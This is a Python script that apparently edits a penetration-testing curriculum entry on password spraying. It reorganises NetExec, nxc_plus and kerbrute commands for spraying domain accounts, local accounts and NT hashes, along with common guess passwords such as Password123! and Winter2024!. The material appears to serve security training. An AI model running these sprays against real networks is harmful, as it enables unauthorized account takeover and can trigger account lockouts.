"""v3-ad-5 Password spraying: DOMAIN SPRAY / LOCAL SPRAY sections, one guess line,
kerbrute on <PASS>, lists named as files in the folder you run from."""
import json
p = 'curriculum.json'; c = json.load(open(p)); x = {i['id']: i for i in c}['v3-ad-5']
C, A = x['commands'], x['alternatives']
by = {m['cmd']: m for m in C + A}
D, L = 'DOMAIN SPRAY', 'LOCAL SPRAY'
LISTS = ("users_domain.txt comes from Loot → Download lists: your domain-scope accounts plus every name you add "
         "under \"Add enumerated usernames\". Run from the folder that holds it. Fill it first with nxc ldap "
         "--users-export, or it only holds accounts you already have a credential for")

pol = by["nxc smb $DC_IP -u 'user' -p 'password' --pass-pol"]
pol['section'] = D
net = by['net accounts /domain']
net.update(section=D, fallback=True, useWhen='you are on a domain-joined Windows box')
plus = by["nxc_plus -t $DC_IP -U ~/loot/users_domain.txt -p '<PASS>' -d '<DOMAIN>' --spray"]
plus.update(cmd="nxc_plus -t $DC_IP -U users_domain.txt -p '<PASS>' -d '<DOMAIN>' --spray", section=D, note=LISTS)
plain = by["nxc smb $DC_IP -u ~/loot/users_domain.txt -p '<PASS>' -d '<DOMAIN>' --continue-on-success"]
plain.update(cmd="nxc smb $DC_IP -u users_domain.txt -p '<PASS>' -d '<DOMAIN>' --continue-on-success", section=D,
             fallback=True, useWhen='nxc_plus is missing or errors',
             explanation='Plain nxc, same spray. --continue-on-success is required, or nxc stops at the first valid pair')
plain.pop('note', None)
guess = by["nxc smb $DC_IP -u ~/loot/users_domain.txt -p 'Password123!' -d domain.local --continue-on-success"]
guess = {"cmd": "nxc smb $DC_IP -u users_domain.txt -p 'Password123!' -d '<DOMAIN>' --continue-on-success",
         "explanation": "One guess per round: Password123! first, then Season+year (Winter2024!), then CompanyName1! - each is one attempt per account against the lockout budget",
         "section": D, "fallback": True, "useWhen": "no password to reuse yet"}
kerb = {"cmd": "kerbrute passwordspray -d '<DOMAIN>' --dc $DC_IP users_domain.txt '<PASS>'",
        "explanation": "The same spray over Kerberos pre-authentication rather than SMB logons - the Active cred's password against every name",
        "section": D, "fallback": True, "useWhen": "SMB is filtered, or you want Kerberos pre-auth instead of SMB logons"}

local = [
    {"cmd": "nxc smb $IP -u Administrator -p '' --local-auth", "section": L,
     "explanation": "Lockout check: only to see that the box answers local logons. Do not spray local creds blindly - local lockout policies exist too"},
    {"cmd": "nxc smb $IP -u users_local.txt -p passwords_local.txt --local-auth --continue-on-success", "section": L,
     "explanation": "Every local user against every local password, on this box's own SAM. (Pwn3d!) is local admin",
     "note": "users_local.txt / passwords_local.txt / hashes_local.txt come from Loot → Download lists (local-scope creds). Run from the folder that holds them"},
    {"cmd": "nxc_plus -t $IP -U users_local.txt -P passwords_local.txt --spray", "section": L, "fallback": True,
     "useWhen": "you want SMB, WinRM, RDP, MSSQL and the rest tried in one go",
     "explanation": "nxc_plus variant: every protocol, local and domain pass, never stops at a hit"},
    {"cmd": "nxc smb $IP -u users_local.txt -H hashes_local.txt --local-auth --continue-on-success", "section": L,
     "explanation": "Hash spray: every local user against every local NT hash. A reused local Administrator hash shows (Pwn3d!) on each box that shares it"},
    {"cmd": "nxc_plus -t $IP -U users_local.txt -H hashes_local.txt --spray", "section": L, "fallback": True,
     "useWhen": "you want SMB, WinRM, RDP, MSSQL and the rest tried in one go",
     "explanation": "nxc_plus variant of the hash spray"},
]
x['commands'] = [pol]
x['alternatives'] = [net, plus, plain, guess, kerb] + local
x['workflow'] = True
x['interpretation'] = x['interpretation'].replace('the three candidate passwords here are patterns', 'the guesses here are patterns')
assert 'the guesses here' in x['interpretation']
json.dump(c, open(p, 'w'), indent=1, ensure_ascii=False); open(p, 'a').write('\n')
